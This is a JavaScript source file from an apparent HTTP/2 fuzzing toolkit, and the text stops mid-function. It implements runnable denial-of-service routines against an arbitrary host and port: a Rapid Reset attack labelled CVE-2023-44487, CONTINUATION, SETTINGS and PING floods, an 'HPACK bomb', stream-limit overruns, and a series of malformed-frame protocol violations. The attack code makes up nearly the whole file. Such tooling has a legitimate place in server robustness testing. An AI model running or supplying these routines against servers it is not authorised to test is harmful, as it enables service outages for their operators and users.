// http2-fuzzer-core/lib/cve_scenarios.js
const HTTP2Client = require('./http2_client');
const { createFrameHeader, FrameType, Flag } = require('./frame_generator');
// For now, simple HEADERS and RST_STREAM. Full HPACK encoding will be needed for proper headers.
// This is a simplified representation for demonstration.

/**
 * Implements a simplified Rapid Reset Attack scenario (CVE-2023-44487).
 * Sends a large number of HEADERS frames followed by immediate RST_STREAM frames.
 * This version uses raw bytes for basic frames. A full HPACK encoder is needed for realistic HEADERS.
 * @param {string} host - The target host.
 * @param {number} port - The target port.
 * @param {number} numResets - Number of rapid resets to perform.
 * @param {boolean} useTls - Whether to use TLS.
 * @param {object} tlsOptions - TLS options for the client.
 */
async function rapidResetAttack(host, port, numResets = 1000, useTls = true, tlsOptions = {}) {
    console.log(`[CVE] Initiating Rapid Reset Attack against ${host}:${port} with ${numResets} resets.`);
    const client = new HTTP2Client(host, port, { ...tlsOptions, rawFuzzingMode: true, useTls });

    try {
        await client.connect();
        const socket = client.socket;

        if (!socket) {
            console.error('Failed to get raw socket for Rapid Reset Attack.');
            return false;
        }

        // Send connection preface (empty SETTINGS frame)
        // A real HTTP/2 connection starts with a client connection preface
        // which is a SETTINGS frame.
        const prefaceSettings = createFrameHeader(0, FrameType.SETTINGS, 0, 0);
        socket.write(prefaceSettings);

        let streamId = 1;
        for (let i = 0; i < numResets; i++) {
            // Simplified HEADERS frame (needs HPACK for real headers)
            // For a basic test, we'll just create a minimal HEADERS frame.
            // A real HEADERS frame payload would be HPACK-encoded.
            // Length: 4 (for stream dependency + weight) + some header data (placeholder)
            const headersPayload = Buffer.from([0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00]); // Placeholder for HPACK-encoded headers
            const headersFrame = createFrameHeader(headersPayload.length, FrameType.HEADERS, Flag.END_HEADERS, streamId);
            socket.write(Buffer.concat([headersFrame, headersPayload]));

            // RST_STREAM frame
            const rstStreamPayload = Buffer.alloc(4);
            rstStreamPayload.writeUInt32BE(0x08, 0); // PROTOCOL_ERROR (example error code)
            const rstStreamFrame = createFrameHeader(rstStreamPayload.length, FrameType.RST_STREAM, 0, streamId);
            socket.write(Buffer.concat([rstStreamFrame, rstStreamPayload]));

            streamId += 2; // Client-initiated streams must use odd-numbered stream IDs
            if (i % 100 === 0) {
                console.log(`Sent ${i + 1} resets...`);
            }
        }
        console.log(`[CVE] Rapid Reset Attack completed with ${numResets} resets.`);
        return true;

    } catch (error) {
        console.error(`[CVE] Rapid Reset Attack failed: ${error.message}`);
        return false;
    } finally {
        client.disconnect();
    }
}

/**
 * Implements a simplified CONTINUATION Flood scenario.
 * Sends a HEADERS frame followed by multiple CONTINUATION frames without the END_HEADERS flag.
 * This is a raw byte implementation. Full HPACK encoder is needed for realistic headers.
 * @param {string} host - The target host.
 * @param {number} port - The target port.
 * @param {number} numContinuationFrames - Number of CONTINUATION frames to send.
 * @param {boolean} useTls - Whether to use TLS.
 * @param {object} tlsOptions - TLS options for the client.
 */
async function continuationFlood(host, port, numContinuationFrames = 100, useTls = true, tlsOptions = {}) {
    console.log(`[CVE] Initiating CONTINUATION Flood against ${host}:${port} with ${numContinuationFrames} CONTINUATION frames.`);
    const client = new HTTP2Client(host, port, { ...tlsOptions, rawFuzzingMode: true, useTls });

    try {
        await client.connect();
        const socket = client.socket;

        if (!socket) {
            console.error('Failed to get raw socket for CONTINUATION Flood.');
            return false;
        }

        // Send connection preface
        const prefaceSettings = createFrameHeader(0, FrameType.SETTINGS, 0, 0);
        socket.write(prefaceSettings);

        const streamId = 1; // Use stream 1 for this test

        // Simplified HEADERS frame (without END_HEADERS flag)
        const initialHeadersPayload = Buffer.from([0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00]); // Placeholder
        const headersFrame = createFrameHeader(initialHeadersPayload.length, FrameType.HEADERS, 0, streamId); // No END_HEADERS
        socket.write(Buffer.concat([headersFrame, initialHeadersPayload]));

        // Send CONTINUATION frames without END_HEADERS flag
        const continuationPayload = Buffer.from([0x01, 0x02, 0x03, 0x04]); // Small arbitrary data
        for (let i = 0; i < numContinuationFrames; i++) {
            const flags = (i === numContinuationFrames - 1) ? Flag.END_HEADERS : 0; // Only last frame has END_HEADERS
            const continuationFrame = createFrameHeader(continuationPayload.length, FrameType.CONTINUATION, flags, streamId);
            socket.write(Buffer.concat([continuationFrame, continuationPayload]));
            if (i % 10 === 0) {
                console.log(`Sent ${i + 1} CONTINUATION frames...`);
            }
        }
        console.log(`[CVE] CONTINUATION Flood completed with ${numContinuationFrames} frames.`);
        return true;

    } catch (error) {
        console.error(`[CVE] CONTINUATION Flood failed: ${error.message}`);
        return false;
    } finally {
        client.disconnect();
    }
}

/**
 * Implements a SETTINGS Flood scenario.
 * Sends a large number of SETTINGS frames to the target.
 * @param {string} host - The target host.
 * @param {number} port - The target port.
 * @param {number} numSettingsFrames - Number of SETTINGS frames to send.
 * @param {boolean} useTls - Whether to use TLS.
 * @param {object} tlsOptions - TLS options for the client.
 */
async function settingsFlood(host, port, numSettingsFrames = 100, useTls = true, tlsOptions = {}) {
    console.log(`[FUZZ] Initiating SETTINGS Flood against ${host}:${port} with ${numSettingsFrames} frames.`);
    const client = new HTTP2Client(host, port, { ...tlsOptions, rawFuzzingMode: true, useTls });

    try {
        await client.connect();
        const socket = client.socket;

        if (!socket) {
            console.error('Failed to get raw socket for SETTINGS Flood.');
            return false;
        }

        // Send connection preface
        const prefaceSettings = createFrameHeader(0, FrameType.SETTINGS, 0, 0);
        socket.write(prefaceSettings);

        // Send SETTINGS frames
        const settingsPayload = Buffer.from([]); // Empty payload
        for (let i = 0; i < numSettingsFrames; i++) {
            const settingsFrame = createFrameHeader(settingsPayload.length, FrameType.SETTINGS, 0, 0);
            socket.write(Buffer.concat([settingsFrame, settingsPayload]));
            if (i % 10 === 0) {
                console.log(`Sent ${i + 1} SETTINGS frames...`);
            }
        }
        console.log(`[FUZZ] SETTINGS Flood completed with ${numSettingsFrames} frames.`);
        return true;

    } catch (error) {
        console.error(`[FUZZ] SETTINGS Flood failed: ${error.message}`);
        return false;
    } finally {
        client.disconnect();
    }
}

/**
 * Implements a PING Flood scenario.
 * Sends a large number of PING frames to the target.
 * @param {string} host - The target host.
 * @param {number} port - The target port.
 * @param {number} numPingFrames - Number of PING frames to send.
 * @param {boolean} useTls - Whether to use TLS.
 * @param {object} tlsOptions - TLS options for the client.
 */
async function pingFlood(host, port, numPingFrames = 100, useTls = true, tlsOptions = {}) {
    console.log(`[FUZZ] Initiating PING Flood against ${host}:${port} with ${numPingFrames} frames.`);
    const client = new HTTP2Client(host, port, { ...tlsOptions, rawFuzzingMode: true, useTls });

    try {
        await client.connect();
        const socket = client.socket;

        if (!socket) {
            console.error('Failed to get raw socket for PING Flood.');
            return false;
        }

        // Send connection preface
        const prefaceSettings = createFrameHeader(0, FrameType.SETTINGS, 0, 0);
        socket.write(prefaceSettings);

        // Send PING frames
        const pingPayload = Buffer.alloc(8); // PING frames have an 8-byte payload
        for (let i = 0; i < numPingFrames; i++) {
            const pingFrame = createFrameHeader(pingPayload.length, FrameType.PING, 0, 0);
            socket.write(Buffer.concat([pingFrame, pingPayload]));
            if (i % 10 === 0) {
                console.log(`Sent ${i + 1} PING frames...`);
            }
        }
        console.log(`[FUZZ] PING Flood completed with ${numPingFrames} frames.`);
        return true;

    } catch (error) {
        console.error(`[FUZZ] PING Flood failed: ${error.message}`);
        return false;
    } finally {
        client.disconnect();
    }
}

/**
 * Implements an Empty Frames Flood scenario.
 * Sends a large number of empty DATA frames to the target.
 * @param {string} host - The target host.
 * @param {number} port - The target port.
 * @param {number} numEmptyFrames - Number of empty frames to send.
 * @param {boolean} useTls - Whether to use TLS.
 * @param {object} tlsOptions - TLS options for the client.
 */
async function emptyFramesFlood(host, port, numEmptyFrames = 100, useTls = true, tlsOptions = {}) {
    console.log(`[FUZZ] Initiating Empty Frames Flood against ${host}:${port} with ${numEmptyFrames} frames.`);
    const client = new HTTP2Client(host, port, { ...tlsOptions, rawFuzzingMode: true, useTls });

    try {
        await client.connect();
        const socket = client.socket;

        if (!socket) {
            console.error('Failed to get raw socket for Empty Frames Flood.');
            return false;
        }

        // Send connection preface
        const prefaceSettings = createFrameHeader(0, FrameType.SETTINGS, 0, 0);
        socket.write(prefaceSettings);

        const streamId = 1; // Use stream 1 for this test

        // Simplified HEADERS frame to open the stream
        const initialHeadersPayload = Buffer.from([0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00]); // Placeholder
        const headersFrame = createFrameHeader(initialHeadersPayload.length, FrameType.HEADERS, Flag.END_HEADERS, streamId);
        socket.write(Buffer.concat([headersFrame, initialHeadersPayload]));


        // Send empty DATA frames
        const emptyPayload = Buffer.from([]);
        for (let i = 0; i < numEmptyFrames; i++) {
            const flags = (i === numEmptyFrames - 1) ? Flag.END_STREAM : 0; // Only last frame has END_STREAM
            const dataFrame = createFrameHeader(emptyPayload.length, FrameType.DATA, flags, streamId);
            socket.write(Buffer.concat([dataFrame, emptyPayload]));
            if (i % 10 === 0) {
                console.log(`Sent ${i + 1} empty DATA frames...`);
            }
        }
        console.log(`[FUZZ] Empty Frames Flood completed with ${numEmptyFrames} frames.`);
        return true;

    } catch (error) {
        console.error(`[FUZZ] Empty Frames Flood failed: ${error.message}`);
        return false;
    } finally {
        client.disconnect();
    }
}

/**
 * Attempts to open more streams than the server's advertised SETTINGS_MAX_CONCURRENT_STREAMS limit.
 * @param {string} host - The target host.
 * @param {number} port - The target port.
 * @param {boolean} useTls - Whether to use TLS.
 * @param {object} tlsOptions - TLS options for the client.
 */
async function ignoreMaxConcurrentStreams(host, port, useTls = true, tlsOptions = {}) {
    console.log(`[FUZZ] Initiating Ignore Max Concurrent Streams against ${host}:${port}.`);
    const client = new HTTP2Client(host, port, { ...tlsOptions, rawFuzzingMode: true, useTls });

    try {
        await client.connect();
        const socket = client.socket;

        if (!socket) {
            console.error('Failed to get raw socket for Ignore Max Concurrent Streams.');
            return false;
        }

        // Send connection preface
        const prefaceSettings = createFrameHeader(0, FrameType.SETTINGS, 0, 0);
        socket.write(prefaceSettings);

        let maxStreams = 100; // Default value if not advertised by the server
        const serverSettings = await new Promise((resolve) => {
            socket.once('data', (data) => {
                // Super simplified parser for SETTINGS frame
                let offset = 0;
                while (offset < data.length) {
                    const length = data.readUIntBE(offset, 3);
                    const type = data.readUInt8(offset + 3);
                    if (type === FrameType.SETTINGS) {
                        const payload = data.slice(offset + 9, offset + 9 + length);
                        for (let i = 0; i < payload.length; i += 6) {
                            const id = payload.readUInt16BE(i);
                            if (id === 0x3) { // SETTINGS_MAX_CONCURRENT_STREAMS
                                maxStreams = payload.readUInt32BE(i + 2);
                                console.log(`[FUZZ] Server advertised SETTINGS_MAX_CONCURRENT_STREAMS: ${maxStreams}`);
                                resolve(true);
                                return;
                            }
                        }
                    }
                    offset += 9 + length;
                }
                resolve(false);
            });
        });

        if (!serverSettings) {
            console.log('[FUZZ] Could not determine SETTINGS_MAX_CONCURRENT_STREAMS, using default of 100.');
        }

        const streamsToOpen = maxStreams + 10; // Try to open 10 more streams than the limit
        console.log(`[FUZZ] Attempting to open ${streamsToOpen} streams...`);

        let streamId = 1;
        for (let i = 0; i < streamsToOpen; i++) {
            const headersPayload = Buffer.from([0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00]); // Placeholder
            const headersFrame = createFrameHeader(headersPayload.length, FrameType.HEADERS, Flag.END_HEADERS, streamId);
            socket.write(Buffer.concat([headersFrame, headersPayload]));
            streamId += 2;
            if (i % 10 === 0) {
                console.log(`Sent ${i + 1} HEADERS frames...`);
            }
        }

        console.log(`[FUZZ] Ignore Max Concurrent Streams completed.`);
        return true;

    } catch (error) {
        console.error(`[FUZZ] Ignore Max Concurrent Streams failed: ${error.message}`);
        return false;
    } finally {
        client.disconnect();
    }
}

/**
 * Sends erratic WINDOW_UPDATE frames.
 * @param {string} host - The target host.
 * @param {number} port - The target port.
 * @param {boolean} useTls - Whether to use TLS.
 * @param {object} tlsOptions - TLS options for the client.
 */
async function erraticWindowUpdate(host, port, useTls = true, tlsOptions = {}) {
    console.log(`[FUZZ] Initiating Erratic WINDOW_UPDATE against ${host}:${port}.`);
    const client = new HTTP2Client(host, port, { ...tlsOptions, rawFuzzingMode: true, useTls });

    try {
        await client.connect();
        const socket = client.socket;

        if (!socket) {
            console.error('Failed to get raw socket for Erratic WINDOW_UPDATE.');
            return false;
        }

        // Send connection preface
        const prefaceSettings = createFrameHeader(0, FrameType.SETTINGS, 0, 0);
        socket.write(prefaceSettings);

        const streamId = 1;

        // Open a stream
        const headersPayload = Buffer.from([0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00]); // Placeholder
        const headersFrame = createFrameHeader(headersPayload.length, FrameType.HEADERS, Flag.END_HEADERS, streamId);
        socket.write(Buffer.concat([headersFrame, headersPayload]));

        // 1. Send WINDOW_UPDATE with 0 increment
        console.log('[FUZZ] Sending WINDOW_UPDATE with 0 increment...');
        const windowUpdatePayload_Zero = Buffer.alloc(4);
        windowUpdatePayload_Zero.writeUInt32BE(0, 0);
        const windowUpdateFrame_Zero = createFrameHeader(4, FrameType.WINDOW_UPDATE, 0, streamId);
        socket.write(Buffer.concat([windowUpdateFrame_Zero, windowUpdatePayload_Zero]));

        // 2. Send WINDOW_UPDATE for a closed stream
        console.log('[FUZZ] Sending WINDOW_UPDATE for a closed stream...');
        const rstStreamPayload = Buffer.alloc(4);
        rstStreamPayload.writeUInt32BE(0x08, 0); // PROTOCOL_ERROR
        const rstStreamFrame = createFrameHeader(rstStreamPayload.length, FrameType.RST_STREAM, 0, streamId);
        socket.write(Buffer.concat([rstStreamFrame, rstStreamPayload]));

        const windowUpdatePayload_Closed = Buffer.alloc(4);
        windowUpdatePayload_Closed.writeUInt32BE(100, 0);
        const windowUpdateFrame_Closed = createFrameHeader(4, FrameType.WINDOW_UPDATE, 0, streamId);
        socket.write(Buffer.concat([windowUpdateFrame_Closed, windowUpdatePayload_Closed]));


        // 3. Send WINDOW_UPDATE with stream ID 0
        console.log('[FUZZ] Sending WINDOW_UPDATE with stream ID 0...');
        const windowUpdatePayload_Stream0 = Buffer.alloc(4);
        windowUpdatePayload_Stream0.writeUInt32BE(100, 0);
        const windowUpdateFrame_Stream0 = createFrameHeader(4, FrameType.WINDOW_UPDATE, 0, 0);
        socket.write(Buffer.concat([windowUpdateFrame_Stream0, windowUpdatePayload_Stream0]));

        // 4. Send WINDOW_UPDATE with a large increment
        console.log('[FUZZ] Sending WINDOW_UPDATE with a large increment...');
        const windowUpdatePayload_Large = Buffer.alloc(4);
        windowUpdatePayload_Large.writeUInt32BE(0x7FFFFFFF, 0); // Max possible value
        const windowUpdateFrame_Large = createFrameHeader(4, FrameType.WINDOW_UPDATE, 0, streamId + 2); // New stream
        socket.write(Buffer.concat([windowUpdateFrame_Large, windowUpdatePayload_Large]));


        console.log(`[FUZZ] Erratic WINDOW_UPDATE completed.`);
        return true;

    } catch (error) {
        console.error(`[FUZZ] Erratic WINDOW_UPDATE failed: ${error.message}`);
        return false;
    } finally {
        client.disconnect();
    }
}

/**
 * Sends various frames that violate the HTTP/2 protocol.
 * @param {string} host - The target host.
 * @param {number} port - The target port.
 * @param {boolean} useTls - Whether to use TLS.
 * @param {object} tlsOptions - TLS options for the client.
 */
async function protocolViolation(host, port, useTls = true, tlsOptions = {}) {
    console.log(`[FUZZ] Initiating Protocol Violation against ${host}:${port}.`);
    const client = new HTTP2Client(host, port, { ...tlsOptions, rawFuzzingMode: true, useTls });

    try {
        await client.connect();
        const socket = client.socket;

        if (!socket) {
            console.error('Failed to get raw socket for Protocol Violation.');
            return false;
        }

        // Send connection preface
        const prefaceSettings = createFrameHeader(0, FrameType.SETTINGS, 0, 0);
        socket.write(prefaceSettings);

        // 1. Send SETTINGS frame with non-zero stream ID
        console.log('[FUZZ] Sending SETTINGS frame with non-zero stream ID...');
        const settingsFrame_nonZeroStreamId = createFrameHeader(0, FrameType.SETTINGS, 0, 1);
        socket.write(settingsFrame_nonZeroStreamId);

        // 2. Send HEADERS frame with stream ID 0
        console.log('[FUZZ] Sending HEADERS frame with stream ID 0...');
        const headersPayload_stream0 = Buffer.from([]);
        const headersFrame_stream0 = createFrameHeader(headersPayload_stream0.length, FrameType.HEADERS, Flag.END_HEADERS, 0);
        socket.write(Buffer.concat([headersFrame_stream0, headersPayload_stream0]));

        // 3. Send CONTINUATION frame without preceding HEADERS
        console.log('[FUZZ] Sending CONTINUATION frame without preceding HEADERS...');
        const continuationPayload = Buffer.from([0x01, 0x02, 0x03, 0x04]);
        const continuationFrame_noHeaders = createFrameHeader(continuationPayload.length, FrameType.CONTINUATION, Flag.END_HEADERS, 3);
        socket.write(Buffer.concat([continuationFrame_noHeaders, continuationPayload]));

        // 4. Send a frame with an undefined type
        console.log('[FUZZ] Sending a frame with an undefined type...');
        const undefinedFrame = createFrameHeader(0, 0xFF, 0, 3);
        socket.write(undefinedFrame);

        // 5. Send DATA frame on an idle stream
        console.log('[FUZZ] Sending DATA frame on an idle stream...');
        const dataPayload = Buffer.from('hello');
        const dataFrame_idleStream = createFrameHeader(dataPayload.length, FrameType.DATA, 0, 5);
        socket.write(Buffer.concat([dataFrame_idleStream, dataPayload]));


        console.log(`[FUZZ] Protocol Violation completed.`);
        return true;

    } catch (error) {
        console.error(`[FUZZ] Protocol Violation failed: ${error.message}`);
        return false;
    } finally {
        client.disconnect();
    }
}

/**
 * Implements an HPACK Bomb attack.
 * Sends a large number of unique headers to exhaust the HPACK dynamic table.
 * @param {string} host - The target host.
 * @param {number} port - The target port.
 * @param {boolean} useTls - Whether to use TLS.
 * @param {object} tlsOptions - TLS options for the client.
 */
async function hpackBomb(host, port, useTls = true, tlsOptions = {}) {
    console.log(`[FUZZ] Initiating HPACK Bomb against ${host}:${port}.`);
    const client = new HTTP2Client(host, port, { ...tlsOptions, rawFuzzingMode: true, useTls });

    try {
        await client.connect();
        const socket = client.socket;

        if (!socket) {
            console.error('Failed to get raw socket for HPACK Bomb.');
            return false;
        }

        // Send connection preface
        const prefaceSettings = createFrameHeader(0, FrameType.SETTINGS, 0, 0);
        socket.write(prefaceSettings);

        const streamId = 1;

        // Construct a large HEADERS frame payload with many unique headers
        const numHeaders = 100;
        let headersPayload = Buffer.from([]);
        for (let i = 0; i < numHeaders; i++) {
            const headerName = `x-header-${i}`;
            const headerValue = `value-${i}`;
            const nameLen = Buffer.alloc(2);
            nameLen.writeUInt16BE(headerName.length, 0);
            const valueLen = Buffer.alloc(2);
            valueLen.writeUInt16BE(headerValue.length, 0);
            const header = Buffer.concat([
                Buffer.from([0x00]), // Indexed Header Field
                nameLen,
                Buffer.from(headerName),
                valueLen,
                Buffer.from(headerValue),
            ]);
            headersPayload = Buffer.concat([headersPayload, header]);
        }

        const headersFrame = createFrameHeader(headersPayload.length, FrameType.HEADERS, Flag.END_HEADERS, streamId);
        socket.write(Buffer.concat([headersFrame, headersPayload]));

        console.log(`[FUZZ] HPACK Bomb completed.`);
        return true;

    } catch (error) {
        console.error(`[FUZZ] HPACK Bomb failed: ${error.message}`);
        return false;
    } finally {
        client.disconnect();
    }
}

/**
 * Sends various invalid headers.
 * @param {string} host - The target host.
 * @param {number} port - The target port.
 * @param {boolean} useTls - Whether to use TLS.
 * @param {object} tlsOptions - TLS options for the client.
 */
async function invalidHeader(host, port, useTls = true, tlsOptions = {}) {
    console.log(`[FUZZ] Initiating Invalid Header against ${host}:${port}.`);
    const client = new HTTP2Client(host, port, { ...tlsOptions, rawFuzzingMode: true, useTls });

    try {
        await client.connect();
        const socket = client.socket;

        if (!socket) {
            console.error('Failed to get raw socket for Invalid Header.');
            return false;
        }

        // Send connection preface
        const prefaceSettings = createFrameHeader(0, FrameType.SETTINGS, 0, 0);
        socket.write(prefaceSettings);

        let streamId = 1;

        // 1. Invalid pseudo-header (after regular header)
        console.log('[FUZZ] Sending invalid pseudo-header...');
        let headersPayload1 = Buffer.from([]);
        const headerName1 = 'x-regular';
        const headerValue1 = 'value';
        let nameLen1 = Buffer.alloc(2);
        nameLen1.writeUInt16BE(headerName1.length, 0);
        let valueLen1 = Buffer.alloc(2);
        valueLen1.writeUInt16BE(headerValue1.length, 0);
        let header1 = Buffer.concat([ Buffer.from([0x00]), nameLen1, Buffer.from(headerName1), valueLen1, Buffer.from(headerValue1) ]);
        headersPayload1 = Buffer.concat([headersPayload1, header1]);
        const pseudoHeaderName1 = ':path';
        const pseudoHeaderValue1 = '/';
        nameLen1 = Buffer.alloc(2);
        nameLen1.writeUInt16BE(pseudoHeaderName1.length, 0);
        valueLen1 = Buffer.alloc(2);
        valueLen1.writeUInt16BE(pseudoHeaderValue1.length, 0);
        header1 = Buffer.concat([ Buffer.from([0x00]), nameLen1, Buffer.from(pseudoHeaderName1), valueLen1, Buffer.from(pseudoHeaderValue1) ]);
        headersPayload1 = Buffer.concat([headersPayload1, header1]);
        const headersFrame1 = createFrameHeader(headersPayload1.length, FrameType.HEADERS, Flag.END_HEADERS, streamId);
        socket.write(Buffer.concat([headersFrame1, headersPayload1]));
        streamId += 2;


        // 2. Invalid characters in header name
        console.log('[FUZZ] Sending invalid characters in header name...');
        const headersPayload2 = Buffer.from([]);
        const headerName2 = 'x-header@';
        const headerValue2 = 'value';
        const nameLen2 = Buffer.alloc(2);
        nameLen2.writeUInt16BE(headerName2.length, 0);
        const valueLen2 = Buffer.alloc(2);
        valueLen2.writeUInt16BE(headerValue2.length, 0);
        const header2 = Buffer.concat([ Buffer.from([0x00]), nameLen2, Buffer.from(headerName2), valueLen2, Buffer.from(headerValue2) ]);
        const headersFrame2 = createFrameHeader(header2.length, FrameType.HEADERS, Flag.END_HEADERS, streamId);
        socket.write(Buffer.concat([headersFrame2, header2]));
        streamId += 2;

        // 3. Very long header name
        console.log('[FUZZ] Sending very long header name...');
        const headersPayload3 = Buffer.from([]);
        const headerName3 = 'x-'.repeat(1000);
        const headerValue3 = 'value';
        const nameLen3 = Buffer.alloc(2);
        nameLen3.writeUInt16BE(headerName3.length, 0);
        const valueLen3 = Buffer.alloc(2);
        valueLen3.writeUInt16BE(headerValue3.length, 0);
        const header3 = Buffer.concat([ Buffer.from([0x00]), nameLen3, Buffer.from(headerName3), valueLen3, Buffer.from(headerValue3) ]);
        const headersFrame3 = createFrameHeader(header3.length, FrameType.HEADERS, Flag.END_HEADERS, streamId);
        socket.write(Buffer.concat([headersFrame3, header3]));
        streamId += 2;


        console.log(`[FUZZ] Invalid Header completed.`);
        return true;

    } catch (error) {
        console.error(`[FUZZ] Invalid Header failed: ${error.message}`);
        return false;
    } finally {
        client.disconnect();
    }
}

/**
 * Sends frames with invalid sizes.
 * @param {string} host - The target host.
 * @param {number} port - The target port.
 * @param {boolean} useTls - Whether to use TLS.
 * @param {object} tlsOptions - TLS options for the client.
 */
async function invalidFrameSize(host, port, useTls = true, tlsOptions = {}) {
    console.log(`[FUZZ] Initiating Invalid Frame Size against ${host}:${port}.`);
    const client = new HTTP2Client(host, port, { ...tlsOptions, rawFuzzingMode: true, useTls });

    try {
        await client.connect();
        const socket = client.socket;

        if (!socket) {
            console.error('Failed to get raw socket for Invalid Frame Size.');
            return false;
        }

        // Send connection preface
        const prefaceSettings = createFrameHeader(0, FrameType.SETTINGS, 0, 0);
        socket.write(prefaceSettings);

        // 1. Send SETTINGS frame with smaller length
        console.log('[FUZZ] Sending SETTINGS frame with smaller length...');
        const settingsPayload = Buffer.alloc(6);
        settingsPayload.writeUInt16BE(0x3, 0); // SETTINGS_MAX_CONCURRENT_STREAMS
        settingsPayload.writeUInt32BE(100, 2);
        const settingsFrame_small = createFrameHeader(settingsPayload.length - 1, FrameType.SETTINGS, 0, 0);
        socket.write(Buffer.concat([settingsFrame_small, settingsPayload]));


        // 2. Send PING frame with larger length
        console.log('[FUZZ] Sending PING frame with larger length...');
        const pingPayload = Buffer.alloc(8);
        const pingFrame_large = createFrameHeader(pingPayload.length + 1, FrameType.PING, 0, 0);
        socket.write(Buffer.concat([pingFrame_large, pingPayload]));


        console.log(`[FUZZ] Invalid Frame Size completed.`);
        return true;

    } catch (error) {
        console.error(`[FUZZ] Invalid Frame Size failed: ${error.message}`);
        return false;
    } finally {
        client.disconnect();
    }
}

/**
 * Sends frames with invalid padding.
 * @param {string} host - The target host.
 * @param {number} port - The target port.
 * @param {boolean} useTls - Whether to use TLS.
 * @param {object} tlsOptions - TLS options for the client.
 */
async function paddingFuzz(host, port, useTls = true, tlsOptions = {}) {
    console.log(`[FUZZ] Initiating Padding Fuzz against ${host}:${port}.`);
    const client = new HTTP2Client(host, port, { ...tlsOptions, rawFuzzingMode: true, useTls });

    try {
        await client.connect();
        const socket = client.socket;

        if (!socket) {
            console.error('Failed to get raw socket for Padding Fuzz.');
            return false;
        }

        // Send connection preface
        const prefaceSettings = createFrameHeader(0, FrameType.SETTINGS, 0, 0);
        socket.write(prefaceSettings);

        const streamId = 1;

        // Send HEADERS frame with invalid padding
        console.log('[FUZZ] Sending HEADERS frame with invalid padding...');
        const headersPayload = Buffer.from([]);
        const padLength = 10;
        const framePayload = Buffer.concat([Buffer.from([padLength]), headersPayload, Buffer.alloc(padLength)]);
        const headersFrame = createFrameHeader(framePayload.length, FrameType.HEADERS, Flag.END_HEADERS | Flag.PADDED, streamId);
        // Now, let's make the padding invalid
        const invalidFrame = Buffer.concat([headersFrame, framePayload]);
        invalidFrame.writeUIntBE(framePayload.length + 1, 0, 3); // Set length to be larger than payload

        socket.write(invalidFrame);


        console.log(`[FUZZ] Padding Fuzz completed.`);
        return true;

    } catch (error) {
        console.error(`[FUZZ] Padding Fuzz failed: ${error.message}`);
        return false;
    } finally {
        client.disconnect();
    }
}

/**
 * Sends PRIORITY frames with invalid priority information.
 * @param {string} host - The target host.
 * @param {number} port - The target port.
 * @param {boolean} useTls - Whether to use TLS.
 * @param {object} tlsOptions - TLS options for the client.
 */
async function priorityFuzz(host, port, useTls = true, tlsOptions = {}) {
    console.log(`[FUZZ] Initiating Priority Fuzz against ${host}:${port}.`);
    const client = new HTTP2Client(host, port, { ...tlsOptions, rawFuzzingMode: true, useTls });

    try {
        await client.connect();
        const socket = client.socket;

        if (!socket) {
            console.error('Failed to get raw socket for Priority Fuzz.');
            return false;
        }

        // Send connection preface
        const prefaceSettings = createFrameHeader(0, FrameType.SETTINGS, 0, 0);
        socket.write(prefaceSettings);

        const streamId = 1;

        // 1. Open a stream
        const headersPayload = Buffer.from([]);
        const headersFrame = createFrameHeader(headersPayload.length, FrameType.HEADERS, Flag.END_HEADERS, streamId);
        socket.write(Buffer.concat([headersFrame, headersPayload]));

        // 2. Send PRIORITY frame with circular dependency
        console.log('[FUZZ] Sending PRIORITY frame with circular dependency...');
        const priorityPayload = Buffer.alloc(5);
        priorityPayload.writeUInt32BE(streamId, 0); // Stream depends on itself
        priorityPayload.writeUInt8(200, 4); // weight
        const priorityFrame = createFrameHeader(priorityPayload.length, FrameType.PRIORITY, 0, streamId);
        socket.write(Buffer.concat([priorityFrame, priorityPayload]));


        console.log(`[FUZZ] Priority Fuzz completed.`);
        return true;

    } catch (error) {
        console.error(`[FUZZ] Priority Fuzz failed: ${error.message}`);
        return false;
    } finally {
        client.disconnect();
    }
}

/**
 * Attempts to violate flow control.
 * @param {string} host - The target host.
 * @param {number} port - The target port.
 * @param {boolean} useTls - Whether to use TLS.
 * @param {object} tlsOptions - TLS options for the client.
 */
async function flowControlFuzz(host, port, useTls = true, tlsOptions = {}) {
    console.log(`[FUZZ] Initiating Flow Control Fuzz against ${host}:${port}.`);
    const client = new HTTP2Client(host, port, { ...tlsOptions, rawFuzzingMode: true, useTls });

    try {
        await client.connect();
        const socket = client.socket;

        if (!socket) {
            console.error('Failed to get raw socket for Flow Control Fuzz.');
            return false;
        }

        // Send connection preface
        const prefaceSettings = createFrameHeader(0, FrameType.SETTINGS, 0, 0);
        socket.write(prefaceSettings);

        let initialWindowSize = 65535; // Default value
        const serverSettings = await new Promise((resolve) => {
            socket.once('data', (data) => {
                // Super simplified parser for SETTINGS frame
                let offset = 0;
                while (offset < data.length) {
                    const length = data.readUIntBE(offset, 3);
                    const type = data.readUInt8(offset + 3);
                    if (type === FrameType.SETTINGS) {
                        const payload = data.slice(offset + 9, offset + 9 + length);
                        for (let i = 0; i < payload.length; i += 6) {
                            const id = payload.readUInt16BE(i);
                            if (id === 0x4) { // SETTINGS_INITIAL_WINDOW_SIZE
                                initialWindowSize = payload.readUInt32BE(i + 2);
                                console.log(`[FUZZ] Server advertised SETTINGS_INITIAL_WINDOW_SIZE: ${initialWindowSize}`);
                                resolve(true);
                                return;
                            }
                        }
                    }
                    offset += 9 + length;
                }
                resolve(false);
            });
        });

        if (!serverSettings) {
            console.log('[FUZZ] Could not determine SETTINGS_INITIAL_WINDOW_SIZE, using default of 65535.');
        }

        const streamId = 1;

        // Open a stream
        const headersPayload = Buffer.from([]);
        const headersFrame = createFrameHeader(headersPayload.length, FrameType.HEADERS, Flag.END_HEADERS, streamId);
        socket.write(Buffer.concat([headersFrame, headersPayload]));

        // Exhaust the window
        console.log('[FUZZ] Exhausting flow control window...');
        const dataPayload = Buffer.alloc(initialWindowSize);
        const dataFrame = createFrameHeader(dataPayload.length, FrameType.DATA, 0, streamId);
        socket.write(Buffer.concat([dataFrame, dataPayload]));

        // Send one more DATA frame
        console.log('[FUZZ] Sending DATA frame with zero window...');
        const extraDataPayload = Buffer.from('hello');
        const extraDataFrame = createFrameHeader(extraDataPayload.length, FrameType.DATA, 0, streamId);
        socket.write(Buffer.concat([extraDataFrame, extraDataPayload]));


        console.log(`[FUZZ] Flow Control Fuzz completed.`);
        return true;

    } catch (error) {
